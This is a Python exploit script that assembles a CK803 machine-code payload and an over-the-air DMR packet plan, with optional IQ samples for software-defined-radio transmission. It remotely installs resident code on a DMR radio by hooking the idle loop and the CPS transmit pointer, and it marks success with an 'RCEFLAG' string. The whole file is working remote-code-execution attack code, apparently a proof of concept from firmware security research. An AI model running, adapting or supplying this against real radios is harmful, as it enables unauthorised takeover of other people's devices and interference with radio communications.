#!/usr/bin/env python3
"""Emit byte-exact CK803 .032 idle/CPS payload and one-packet delivery plan."""
import argparse, json, struct
from pathlib import Path
from compile_dmr_packet import ROOT, BUFFER, make_plan, encode_iq, sha
IDLE=0x423fc
RESIDENT=0x43000
CPS_WRAPPER=0x43080
CPS_TX=0x18000a88
FLAG=0x43100
COUNT=0x43200
ORIGINAL_TX=0x43204
REPLIES=0x43208
STAGE=BUFFER+18

def h(v):return struct.pack('<H',v)
def imm(r,v):
    return h(0xea20|r)+h(v>>16)+h(0xec00|(r<<5)|r)+h(v&65535)
def ld(d,b,off=0):return h(0x9000|(b<<8)|(d<<5)|(off//4))
def st(s,b,off=0):return h(0xb000|(b<<8)|(s<<5)|(off//4))
def store_const(addr,value):return imm(2,addr)+imm(3,value)+st(3,2)
def call(addr):return imm(3,addr)+bytes.fromhex('cd7b')

def resident(required_counter=None):
    # Reuse the independently decoded upstream LED routine, but derive the
    # visible phase from OSTickCtr rather than millions of idle-loop calls.
    led=(ROOT/'source/led-gpio-routine.bin').read_bytes()
    assert led[14:16]==bytes.fromhex('274b')
    led=led[:14]+imm(2,0x42408)+ld(3,2)+led[14:]
    out=bytearray(0x108);out[:len(led)]=led
    w=bytearray();branches=[];guard=None
    if required_counter is not None:
        w.extend(imm(2,required_counter)+ld(3,2)+h(0x3b40)) # cmpnei r3,0
        guard=len(w);w.extend(b'\0\0')
    def check(raw):
        w.extend(raw);branches.append(len(w));w.extend(b'\0\0')
    check(h(0x3948)) # cmpnei r1,8
    for i,x in enumerate(b'\x06DP570UV'):
        check(h(0x8060+i)+h(0xeb43)+h(x)) # ld.b r3,(r0,i); cmpnei32
    w.extend(imm(2,REPLIES)+ld(3,2)+h(0x2300)+st(3,2))
    w.extend(imm(0,FLAG))
    orig=len(w);w.extend(imm(3,ORIGINAL_TX)+ld(3,3)+h(0x780c))
    if guard is not None:w[guard:guard+2]=h(0x0c00|((orig-guard)//2))
    for p in branches:w[p:p+2]=h(0x0800|((orig-p)//2))
    if len(w)>FLAG-CPS_WRAPPER:raise ValueError('wrapper too long')
    out[CPS_WRAPPER-RESIDENT:CPS_WRAPPER-RESIDENT+len(w)]=w
    out[FLAG-RESIDENT:FLAG-RESIDENT+8]=b'\x06RCEFLAG'
    return bytes(out),len(led),len(w)

def build():
    body,ledlen,wraplen=resident()
    def installer(source):
        return (bytes.fromhex('d014')+store_const(IDLE,0)+
                imm(0,RESIDENT)+imm(1,source)+imm(2,len(body))+call(0x2b338)+
                store_const(ORIGINAL_TX,0x0302b2e8)+
                store_const(COUNT,0)+store_const(REPLIES,0)+
                store_const(CPS_TX,CPS_WRAPPER)+store_const(IDLE,RESIDENT)+bytes.fromhex('9014'))
    first=installer(0);first=installer(STAGE+len(first))
    code=first+body
    if len(code)>792:raise ValueError('staging area exceeded')
    return code,body,{'stage':STAGE,'installer_length':len(first),'resident':RESIDENT,'resident_length':len(body),'led_length':ledlen,'cps_wrapper':CPS_WRAPPER,'wrapper_length':wraplen,'idle_hook':IDLE,'cps_tx_slot':CPS_TX,'expected_original_tx':0x0302b2e8,'flag':FLAG,'counter':COUNT,'original_tx':ORIGINAL_TX,'reply_counter':REPLIES,'stage_sha256':sha(code),'resident_sha256':sha(body)}

def main():
    ap=argparse.ArgumentParser(description=__doc__)
    ap.add_argument('--dst',type=int,required=True);ap.add_argument('--src',type=int,default=1234567)
    ap.add_argument('--cc',type=int,default=1);ap.add_argument('--seq',type=int,default=0)
    ap.add_argument('--retries',type=int,default=0)
    ap.add_argument('--mode',choices=['truncated','complete_exact'],default='complete_exact')
    ap.add_argument('--header-copies',type=int,default=1,help='repeat the initial F=1 header for modem acquisition')
    ap.add_argument('--warmup-blocks',type=int,default=64,help='send harmless data bursts before the first header')
    ap.add_argument('--amp',type=float,default=.9)
    ap.add_argument('--iq',choices=['cs8','sc16q11']);ap.add_argument('--out',type=Path,required=True)
    a=ap.parse_args();a.out.mkdir(parents=True,exist_ok=False)
    code,body,layout=build()
    plan,content,frames=make_plan(IDLE,struct.pack('<I',STAGE),mode=a.mode,tail=bytes(6),stage=code,dst=a.dst,src=a.src,cc=a.cc,seq=a.seq,retries=a.retries)
    if a.header_copies<1:raise ValueError('header-copies must be positive')
    if a.header_copies>1:
        if a.retries:raise ValueError('header copies require retries=0')
        frames=[frames[0]]*(a.header_copies-1)+frames
        plan['frame_kinds']=['DATA_HEAD']*a.header_copies+['1/2_DATA']*plan['sent_blocks_per_copy']
        plan['header_copies']=a.header_copies
        plan['frame_bytes_sha256']=sha(b''.join(frames))
    if a.warmup_blocks:
        if a.warmup_blocks<0 or a.retries:raise ValueError('warmup requires a nonnegative count and retries=0')
        kinds=plan.get('frame_kinds',['DATA_HEAD']+['1/2_DATA']*plan['sent_blocks_per_copy'])
        frames=[frames[a.header_copies]]*a.warmup_blocks+frames
        plan['frame_kinds']=['1/2_DATA']*a.warmup_blocks+kinds
        plan['warmup_blocks']=a.warmup_blocks
        plan['frame_bytes_sha256']=sha(b''.join(frames))
    plan['portable_payload']=layout
    for name,b in [('rx-installer.bin',code),('resident-code.bin',body),('dmr-message.bin',content),('dmr-records.bin',b''.join(frames))]:(a.out/name).write_bytes(b)
    if a.iq:
        plan['iq']=encode_iq(plan,frames,a.out/('transmit.'+a.iq),a.iq,a.amp)
        plan['iq']['path']='transmit.'+a.iq
    (a.out/'plan.json').write_text(json.dumps(plan,indent=2)+'\n')
    print(json.dumps(layout,indent=2))
if __name__=='__main__':main()
